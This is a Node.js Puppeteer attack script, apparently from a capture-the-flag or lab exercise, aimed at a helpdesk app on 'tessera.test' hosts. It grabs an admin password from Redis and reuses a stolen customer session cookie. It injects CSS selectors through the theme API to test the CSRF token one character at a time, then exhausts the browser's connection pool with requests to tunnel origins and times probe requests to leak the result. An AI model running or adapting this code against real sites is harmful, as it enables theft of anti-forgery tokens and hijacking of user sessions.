const fs = require('fs');
const http = require('http');
const puppeteer = require('/tmp/olt-tools/node_modules/puppeteer-core');
const HELPDESK = 'http://helpdesk.tessera.test';
const FILES = 'http://files.tessera.test:8081';
const password = require('child_process').execFileSync('redis-cli', ['get', 'bootstrap:admin_password'], { encoding: 'utf8' }).trim();
const customerSid = fs.readFileSync('/tmp/olt-local-cookies.txt', 'utf8').split('\n').find(x => x.includes('tessera_sid')).split('\t').pop();
const token = fs.readFileSync('/tmp/olt-local-settings.html', 'utf8').match(/<code class="token">([^<]+)/)[1];
const tunnels = fs.readFileSync('/tmp/olt-raw-tunnels.txt', 'utf8').trim().split('\n');
const blockerCount = Number(process.env.OLT_BLOCKERS) || 255;
const originCount = Math.ceil(blockerCount / 6) + 1;
const origins = process.env.OLT_LOCAL_POOL
  ? Array.from({ length: originCount }, (_, i) => `http://${i.toString(36)}.localhost:19000`)
  : Array.from({ length: originCount }, (_, i) => `http://${i.toString(36)}-${tunnels[i % tunnels.length]}`);
const tunnel = process.env.OLT_LOCAL_POOL ? 'localhost:19000' : tunnels[0];
const probe = process.env.OLT_LOCAL_POOL ? 'http://aaa.pool.test/fast' : `http://a-${tunnel}/fast`;
const sentinel = process.env.OLT_LOCAL_POOL ? 'http://zzz.pool.test/sentinel' : `http://z-${tunnel}/sentinel`;

function apiTheme(value) {
  return new Promise((resolve, reject) => {
    const req = http.request(HELPDESK + '/api/v1/theme', { method: 'PUT', headers: { Authorization: `Bearer ${token}`, 'Content-Type': 'application/json' } }, res => { res.resume(); res.on('end', resolve); });
    req.on('error', reject); req.end(JSON.stringify({ primary: value }));
  });
}
function cssFor(prefix) {
  let css = `red;background:${Array.from({ length: 15 }, (_, i) => `var(--u${i},none)`).join(',')};`;
  for (let c = 0; c < 15; c++) css += `&:not(:has([value^="${prefix}${c.toString(16)}"])){--u${c}:url(?${c.toString(16)});`;
  if (css.length > 2048) throw new Error(`CSS too long: ${css.length}`);
  return css;
}
(async () => {
  const browser = await puppeteer.launch({ executablePath: process.env.OLT_CHROME || '/usr/local/bin/google-chrome', headless: 'new', args: ['--no-sandbox', '--disable-dev-shm-usage'] });
  const admin = await browser.newPage();
  await admin.goto(HELPDESK + '/login');
  await admin.type('input[name=username]', 'admin'); await admin.type('input[name=password]', password);
  await Promise.all([admin.waitForNavigation(), admin.click('button[type=submit]')]);
  const csrf = await admin.$eval('meta[name=csrf-token]', e => e.content);
  await admin.setCookie({ name: 'tessera_sid', value: customerSid, domain: '.tessera.test', path: '/theme.css', url: FILES + '/' });
  let attacker;
  if (process.env.OLT_MAIN_TARGET) {
    await admin.goto(FILES + '/');
    await admin.evaluate(() => { window.worker = window.open(location.href, 'worker'); });
    await new Promise(r => setTimeout(r, 300));
    const pages = await browser.pages();
    attacker = pages.find(p => p !== admin && p.url() === FILES + '/');
  } else {
    attacker = process.env.OLT_SAME_ORIGIN ? admin : await browser.newPage();
    if (!process.env.OLT_SAME_ORIGIN) await attacker.goto(FILES + '/');
  }
  attacker.on('console', m => console.log('PAGE', m.text()));
  const attackerCdp = await attacker.createCDPSession(); await attackerCdp.send('Network.enable');
  attackerCdp.on('Network.requestWillBeSent', e => { if (/\/(fast|sentinel)\?/.test(e.request.url)) console.log('PRIORITY', e.request.url, e.request.initialPriority); });
  browser.on('targetcreated', async t => {
    if (t.type() !== 'page') return;
    const p = await t.page().catch(() => null); if (!p || p === admin || p === attacker) return;
    const cdp = await p.createCDPSession(); await cdp.send('Network.enable');
    cdp.on('Network.requestWillBeSent', e => { if (e.request.url.includes('/theme.css?')) console.log('TARGET PRIORITY', e.request.url, e.request.initialPriority); });
    p.on('request', r => { if (r.url().includes('/theme.css')) console.log('TARGET REQ', r.url()); });
    p.on('response', async r => { if (r.url().endsWith('/theme.css')) console.log('TARGET CSS', (await r.text()).slice(0, 180)); });
  });
  await apiTheme(cssFor(''));
  console.log('Expected count:', parseInt(csrf[0], 16), 'CSRF prefix:', csrf.slice(0, 4), 'Origins:', origins.length);
  const result = await attacker.evaluate(async ({ origins, probe, sentinel, settings, blockerCount, originCount, mainTarget }) => {
    const sleep = ms => new Promise(r => setTimeout(r, ms));
    const blockers = [];
    function block(url) { const c = new AbortController(); blockers.push(c); fetch(url, { mode: 'no-cors', signal: c.signal }).catch(() => {}); return c; }
    function image(url, done) { return new Promise(resolve => { const i = new Image(); i.onload = i.onerror = () => { if (done) window.sentinelDone = true; resolve(); }; i.src = url; }); }
    let n = 0;
    for (let i = 0; i < originCount - 1; i++) for (let j = 0; j < 6 && n < blockerCount; j++, n++) block(`${origins[i]}/block?i=${n}`);
    console.log('Filled blockers', n);
    await sleep(2500);
    const target = mainTarget ? window.opener : window.open(settings, 'target');
    if (mainTarget) target.location.href = settings;
    target.blur(); window.focus();
    console.log('TARGET OPEN', !!target);
    await sleep(0);
    const last = block(`${origins[originCount - 1]}/block?last=1&ms=2000`);
    window.sentinelDone = false;
    fetch(`${sentinel}?x=${Date.now()}`, { mode: 'no-cors', priority: 'low' }).catch(() => {}).finally(() => { window.sentinelDone = true; });
    await sleep(1000);
    const start = performance.now();
    let count = 0;
    for (; count < 20 && !window.sentinelDone; count++) await fetch(`${probe}?n=${count}&t=${Date.now()}`, { mode: 'no-cors', priority: 'high' }).catch(() => {});
    const elapsed = Math.round(performance.now() - start);
    for (const controller of blockers) controller.abort();
    if (!mainTarget) target.close();
    return { count, done: window.sentinelDone, elapsed };
  }, { origins, probe, sentinel, settings: HELPDESK + '/settings', blockerCount, originCount, mainTarget: !!process.env.OLT_MAIN_TARGET });
  console.log('RESULT', result);
  await browser.close();
})();
